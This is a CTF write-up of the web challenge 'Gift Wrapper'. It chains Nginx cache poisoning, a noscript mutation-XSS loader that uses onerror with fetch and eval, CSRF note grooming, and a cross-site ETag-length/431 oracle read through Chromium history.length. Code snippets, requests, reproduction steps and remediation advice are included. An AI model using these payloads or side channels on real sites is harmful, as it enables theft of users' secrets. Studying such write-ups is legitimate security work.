# Gift Wrapper — Web CTF Writeup

**BackdoorCTF 2026 write-up** — played with team [3p1t0m3](https://ctftime.org/team/426943)

## Challenge information

| Field | Value |
|---|---|
| Challenge | **Gift Wrapper** |
| Category | Web / browser side channels |
| Primary target | `136.71.32.116:6012` with `Host: cache` |
| Reviewer URL | `http://cache:8080/studio?team=<token>` |
| Result | **Solved** |
| Flag | `flag{lbszskyritk}` |

## Executive summary

Gift Wrapper chained four independent weaknesses:

1. **Cache-key omission:** the Studio cache key included the team but excluded the `html` query parameter. A preview containing a payload could therefore be cached and later served at the clean, reportable Studio URL.
2. **Mutation XSS:** DOMPurify's output was passed through a custom serializer that did not escape attribute values. The resulting markup broke out of a `<noscript>` element when parsed by Chrome with scripting enabled, creating an active image error handler.
3. **Cross-site ETag length leak:** CSRF-created Vault notes controlled search-response sizes. A one-byte ETag length difference changed whether a second, conditional request exceeded Node's request-header limit and returned **431**.
4. **Chromium history side channel:** a failed second navigation to the same URL replaced a history entry instead of adding one. The resulting `history.length` difference disclosed the otherwise cross-origin 431 response.

The exploit recovered the flag one character at a time and saved each prefix in a same-origin `/drop` slot. The first live visit produced ambiguous candidates; the second visit resumed from the saved state and completed the flag.

```text
flag{lbszskyritk}
```

---

## 1. Application and reviewer behavior

The supplied source contained three important services:

- **Studio/web:** rendered user-supplied card HTML and provided `/drop` and `/api/report`.
- **Cache:** an Nginx reverse proxy in front of Studio.
- **Vault:** a session-based note application. `GET /` filtered notes with `note.includes(query)`, while `POST /new` accepted cross-site form submissions.

The reviewer behaved as follows:

1. Launch Chrome and create a fresh browser context.
2. Open `http://vault:3000/`.
3. Save the flag as a note.
4. Close that page, retaining the context and its Vault session cookie.
5. Open the submitted Studio URL in a new page in the **same** context.
6. Leave the page open for the configured dwell time (`110000 ms` in the supplied Compose file).

This meant JavaScript running in Studio could submit forms to Vault and have those submissions associated with the reviewer's flag-containing session. CORS did not prevent the form submissions; it only prevented reading the cross-origin responses directly.

The report validator required:

- protocol `http:`;
- host `cache:8080`;
- path `/studio`;
- exactly one query parameter, `team`;
- a charset-valid team token.

A URL fragment was not part of the query-parameter check. This later allowed a second report such as `#backup1` to reuse the same cached page and team while avoiding the bot's exact-URL duplicate check.

---

## 2. Cache poisoning: making the clean report URL malicious

The important Nginx configuration was:

```nginx
proxy_cache_key "$host|$uri|$scope|$rscflag";
proxy_cache_valid 200 3600s;
proxy_ignore_headers Cache-Control Expires Vary;
```

`$uri` did not include the query string. The team argument affected `$scope`, but `html` did not affect the key at all. Consequently, these two requests shared a cache entry:

```text
/studio?team=STATE&html=<payload>
/studio?team=STATE
```

The exploitation sequence was:

1. Request `/studio` and extract newly minted tokens from the form's `input id="team"` value. Two tokens were used: `STATE` and `CODE`.
2. Store the JavaScript extractor at `/drop?t=CODE`.
3. Store the initial checkpoint at `/drop?t=STATE`:

   ```json
   {"known":"flag{","done":false,"flag":null,"error":null}
   ```

4. Prime the cache:

   ```http
   GET /studio?team=STATE&html=<loader>
   Host: cache
   ```

   The observed response was `X-Cache-Status: MISS`.

5. Request the clean URL:

   ```http
   GET /studio?team=STATE
   Host: cache
   ```

   The observed response was `X-Cache-Status: HIT` and contained the active breakout.

6. Submit the clean URL to the reviewer:

   ```http
   POST /api/report
   Content-Type: application/json

   {"url":"http://cache:8080/studio?team=STATE"}
   ```

A `202` response meant that the visit was queued, not that the exploit had executed. A `429` response during testing meant that the reviewer queue was full.

### The loader used by the successful live visit

```html
<img title="&quot;></noscript><img src=x onerror=&quot;(async()=>{eval(await(await fetch('/drop?t=CODE')).text())})()&quot;>">
```

`CODE` above is a placeholder for the second minted token. The real loader was 154 characters. It fetched the much larger extractor from the same origin and evaluated it inside an async function.

---

## 3. Mutation XSS through serialization and `<noscript>`

Studio sanitized the submitted fragment with DOMPurify, but then rendered it using this custom attribute serializer:

```js
const attrs = (n) => Array.from(n.attributes || [])
  .map((a) => `${a.name}="${a.value}"`)
  .join(' ');
```

Attribute values were inserted without HTML escaping. The sanitized result was placed inside:

```html
<noscript>...serialized preview...</noscript>
```

For the loader above, the security-relevant serialized output was:

```html
<noscript><img title=""></noscript><img src=x onerror="(async()=>{eval(await(await fetch('/drop?t=CODE')).text())})()">"></noscript>
```

There are two parsing stages to distinguish:

- **DOMPurify/JSDOM stage:** the original payload is parsed and sanitized as an attribute-containing fragment.
- **Chrome document stage:** with scripting enabled, `<noscript>` contents are parsed differently. The serializer's literal `</noscript>` closes the element early, and the following `<img src=x onerror=...>` becomes active markup.

The image fails to load `x`, firing `onerror`. The payload did not need a literal `<script>`, `javascript:`, `data:text/html`, or an iframe, so it did not trigger Studio's explicit substring guards.

This was therefore not simply "DOMPurify allowed an event handler." It was a **sanitizer/serializer/browser parser differential**.

---

## 4. `/drop`: code staging and persistent checkpoints

`/drop` accepted a valid minted token as `t` and stored plain text. Relevant limits from the supplied source were:

- maximum value length: 4096 JavaScript characters;
- TTL: 600000 ms;
- maximum entries: 512;
- oldest-entry eviction when the store exceeded its bound.

A `POST` deleted and reinserted the key, refreshing its TTL and recency. A `GET` did not reinsert it, so reads alone did not protect an entry from LRU eviction.

Two slots had distinct purposes:

| Slot | Contents |
|---|---|
| `CODE` | Minified JavaScript fetched and evaluated by the loader |
| `STATE` | JSON checkpoint containing `known`, `done`, `flag`, and `error` |

The successful live code slot was 3712 bytes. A monitor periodically reposted it and polled the state slot. Empty state slots were restored from the latest observed checkpoint; nonempty checkpoints were not blindly overwritten because that could race the exploit and restore an older prefix.

At startup, the extractor read `STATE`. If a checkpoint contained `known`, it resumed from that prefix and cleared the old error. After every recovered character it posted the new state. It also saved state on errors.

An optional external HTTP beacon was tested during development, but no live reviewer beacons arrived. It was **not required** for the solution. The readable reproduction linked at the end removes that experimental beacon and retains the same-origin `/drop` checkpoint mechanism.

---

## 5. Building the ETag length oracle

### 5.1 Response-size control

The Vault's initial template was 1736 bytes. Each rendered note added 25 bytes of markup overhead in addition to its contents.

The extractor used three principal note lengths:

```js
const total = 4095 - 1736 - 75; // 2284
const lengths = [761, 761, 762];
```

Thus three matching notes produced:

```text
1736 + (761 + 761 + 762) + (3 × 25) = 4095 bytes
```

`4095` is `0xfff`, whose hexadecimal representation has three digits. Adding enough matching content to reach `0x1000` or above introduces a fourth hexadecimal digit. Since the ETag contained the content length in hexadecimal, this changed the ETag length by one byte.

For the dummy flag `flag{test_secret}`, controlled measurements included:

| Query | Matching notes | Response size | Interpretation |
|---|---|---:|---|
| `flag{X` | 3 synthetic base notes | 4095 | Negative calibration control |
| `flag{Q` | 3 base notes + 1 extra `Q` note | 4126 | Positive control |
| `flag{a` | 3 candidate-group notes | 4095 | Wrong candidate |
| `flag{t` | 3 candidate-group notes + the flag note | 4137 | Correct next character |

The arithmetic for the positive controls is exact:

- `flag{Q` is six characters; its extra note adds `6 + 25 = 31` bytes: `4095 + 31 = 4126`.
- `flag{test_secret}` is 17 characters; the flag note adds `17 + 25 = 42` bytes: `4095 + 42 = 4137`.

Both larger responses crossed the hexadecimal ETag boundary; the 4095-byte responses did not.

### 5.2 Note grooming for a prefix

For a known prefix `K`, `prepare(K)` created:

1. Three base notes containing `K + "X" + "*" + K + "Q"`, padded to the controlled lengths.
2. Three notes for each candidate group, containing the grouped strings `K + c` separated by `*` and padded identically.
3. One additional short note containing `K + "Q"`.

The candidate alphabet was:

```js
abcdefghijklmnopqrstuvwxyz0123456789_}
```

This construction gave wrong candidates and the negative calibration query the same controlled baseline. A correct candidate additionally matched the reviewer's flag note. The extra `Q` note supplied an independent positive control.

Notes were submitted with forms targeting named popups:

```js
const w = window.open('about:blank', name);
const f = document.createElement('form');
f.method = 'POST';
f.action = 'http://vault:3000/new';
f.target = name;
// Add input[name=note], append, submit, then remove the form.
```

Up to six unique targets were used in parallel. The explicit **`window.open`** was essential: inside an inline event handler, unqualified `open()` can resolve to `document.open`, which erases the current document instead of opening a popup.

---

## 6. Turning the ETag difference into a readable boolean

### 6.1 Conditional requests and Node's header limit

Each attempt used a fresh URL with a random nonce and a controlled `pad` parameter:

```text
http://vault:3000/?query=<prefix>&pad=<random nonce + padding>
```

The popup navigated to that URL twice:

1. The first navigation received a normal response and associated its ETag with the URL.
2. The second navigation to the same URL sent `If-None-Match`.

The padding placed the request close to Node's 16 KiB request-header limit. A one-byte-longer ETag made the conditional request one byte larger:

- **Crossed the limit:** the second request failed with **431 Request Header Fields Too Large**.
- **Stayed below the limit:** the second request succeeded.

At the calibrated padding, the correct candidate/positive control produced 431, while wrong candidates/negative calibration did not.

### 6.2 Reading 431 through Chromium history

The cross-origin status code could not be read directly. Instead, the exploit measured the popup's session history:

```js
w.location = initial;
const a = await waitUrl(w, initial);

w.location = url;
await sleep(120);
w.location = url;
await sleep(120);

w.location = final;
const b = await waitUrl(w, final);
const diff = b - a;
```

The observed mapping was:

| `diff` | Meaning | Extractor result |
|---:|---|---|
| 2 | Second same-URL navigation failed with 431 and replaced an entry | `true` / oracle hit |
| 3 | Navigations completed normally | `false` / oracle miss |

Other values and navigation errors were retried. A fresh popup per attempt avoided Chromium's history-length ceiling and prevented old entries from contaminating later measurements.

This ETag/431/history technique was based on the public **Cross-Site ETag Length Leak** research: <https://blog.arkark.dev/2025/12/26/etag-length-leak>. Gift Wrapper required substantial adaptation of the note grooming, calibration, batching, and checkpoint logic.

---

## 7. Calibration and character extraction

### 7.1 Threshold calibration

For `cal = K + "X"`, the extractor binary-searched the padding interval `[9000, 18000]`:

```js
while (right - left > 1) {
  const mid = (left + right) >> 1;
  if (await got(cal, mid)) right = mid;
  else left = mid;
}
```

The returned threshold was the last padding value for which the negative calibration query did **not** produce the 431 indication.

Candidate padding was normalized for URL encoding:

```js
padFor = p => threshold -
  (encodedLength(p) - encodedLength(cal));
```

This mattered especially for `}`: URL encoding expands it to `%7D`. Without compensating for the encoded-length difference, the closing-brace candidate could become a false positive.

Before scanning candidates, the exploit required:

- `K + "X"` to be a negative control;
- `K + "Q"` to be a positive control.

A later prefix could reuse the preceding threshold after adjusting for encoded length, but only if both controls still passed. Otherwise it performed a fresh binary search.

### 7.2 Candidate scan and confirmation

Candidates were tested in batches of four with `Promise.all`. An apparent batch hit was then tested sequentially before being added to the hit list. The exploit required exactly one surviving candidate and performed another confirmation before extending the prefix.

```js
if (hits.length !== 1)
  throw Error('candidate count ' + hits.length + ' ' + hits.join(','));

const c = hits[0];
const next = K + c;
if (!await got(next, padFor(next)))
  throw Error('confirmation failed');

state.known = next;
if (c === '}') {
  state.done = true;
  state.flag = next;
}
await save({error: null});
```

Sequential confirmation reduced navigation-race false positives, but did not make the oracle infallible under live load. Checkpointing and retrying were therefore important.

---

## 8. Live recovery and evidence

Two reports were accepted for the primary team:

```json
{"ok":true,"queued":true,"ahead":118,"active":8,"etaSeconds":1824}
```

The second used the same Studio URL with `#backup1` and was also accepted. Reports for the same team were serialized by the reviewer's per-token inflight limit.

The first visit stopped before saving a character:

```json
{"known":"flag{","done":false,"flag":null,"error":"Error: candidate count 4 j,l,9,}","updated":1797765841668}
```

The second visit recovered successive prefixes, including:

```text
flag{l}
flag{lbs}
flag{lbsz}
flag{lbszsky}
flag{lbszskyritk}
```

It then saved the completed state:

```json
{"known":"flag{lbszskyritk}","done":true,"flag":"flag{lbszskyritk}","error":null,"updated":1797766013635}
```

A separate direct `GET /drop?t=STATE` returned the same JSON, and `known`, `flag`, and the saved flag file were checked for exact equality.

### Local validation

Before the live recovery, Chrome 152 and a Node 25 Vault were used to validate:

- the exact production-style `onerror → fetch → eval` loader;
- exact recovery of `flag{test_secret}`;
- a self-contained inline variant;
- two-visit checkpoint resume with `flag{abc_def_1234567890_xyz}`.

In the longer test, the first visit stopped at:

```text
flag{abc_def_1234567890_
```

with an oracle error. A fresh second browser context resumed from that checkpoint and recovered:

```text
flag{abc_def_1234567890_xyz}
```

This tested the same resume mechanism that made repeated reviewer visits useful.

---

## 9. Reproduction outline

1. Mint separate `STATE` and `CODE` tokens from Studio.
2. Post the minified extractor to `/drop?t=CODE` and the initial JSON checkpoint to `/drop?t=STATE`.
3. Prime `/studio?team=STATE&html=<loader>`.
4. Confirm that `/studio?team=STATE` returns `X-Cache-Status: HIT` and contains `</noscript><img src=x onerror=`.
5. Keep the code slot warm with periodic `POST`s; poll the state slot without overwriting newer nonempty checkpoints.
6. Report `http://cache:8080/studio?team=STATE`.
7. If a visit ends with an error or time limit, report a fragment variant such as `#backup1` to reuse the same team/cache entry and resume from `STATE`.
8. Stop when the state contains `"done":true` and verify that `flag` equals `known`.

The readable reproduction is [`lab/exploit_final_readable.js`](lab/exploit_final_readable.js), with a minified version at [`lab/exploit_final.min.js`](lab/exploit_final.min.js). Replace `STATE_TOKEN` before use and wrap the top-level-await source in an async function when evaluating it as classic script.

---

## 10. Remediation

### Studio and cache

- Include every security-relevant query parameter in the cache key, or do not cache preview responses at all.
- Do not rely on a team scope alone when other query parameters change the response body.
- Replace the custom HTML serializer with context-appropriate escaping and a single well-defined parsing/sanitization pipeline.
- Avoid placing serialized active markup inside `<noscript>` where scripting-enabled parsing differs.
- Deploy a CSP that disallows inline event handlers and `eval` as defense in depth.

### `/drop`

- Bind drop tokens to an authorized team/session and add rate limits.
- Do not use drop values as evaluatable code.
- Treat the 4096-character limit and TTL as resource controls, not security boundaries.

### Vault and browser side channel

- Require CSRF tokens and validate `Origin`/`Referer` on `POST /new`; set an explicit restrictive `SameSite` cookie policy.
- Use a fixed-length, content-independent ETag format rather than exposing a variable-width hexadecimal content length.
- Increasing Node's header limit alone would only move the padding threshold; it would not remove the underlying response-size and conditional-request side channel.

---

## Artifact index

| Artifact | Purpose |
|---|---|
| [`live_primary/FLAG_STATE.txt`](live_primary/FLAG_STATE.txt) | Final live `done:true` checkpoint |
| [`GIFT_WRAPPER_FLAG.txt`](GIFT_WRAPPER_FLAG.txt) | Recovered flag |
| [`live_primary/clean.body`](live_primary/clean.body) | Original cached clean URL containing the active loader |
| [`live_primary/code_beacon.js`](live_primary/code_beacon.js) | Actual staged live code, including the unused experimental beacon |
| [`live_primary/report.body`](live_primary/report.body) | First accepted report response |
| [`live_primary/backup_report.txt`](live_primary/backup_report.txt) | Second accepted report and fragment URL |
| [`lab/exploit_final_readable.js`](lab/exploit_final_readable.js) | Readable reproduction with optional beacon removed |
| [`lab/exploit_final.min.js`](lab/exploit_final.min.js) | Minified reproduction source |
| [`lab/run_loader_local.mjs`](lab/run_loader_local.mjs) | Production-style local loader driver |
| [`lab/run_long_resume.mjs`](lab/run_long_resume.mjs) | Two-visit checkpoint-resume test |
| [`source/wrapped/`](source/wrapped/) | Supplied application source extracted from the challenge archive |

## Final flag

```text
flag{lbszskyritk}
```
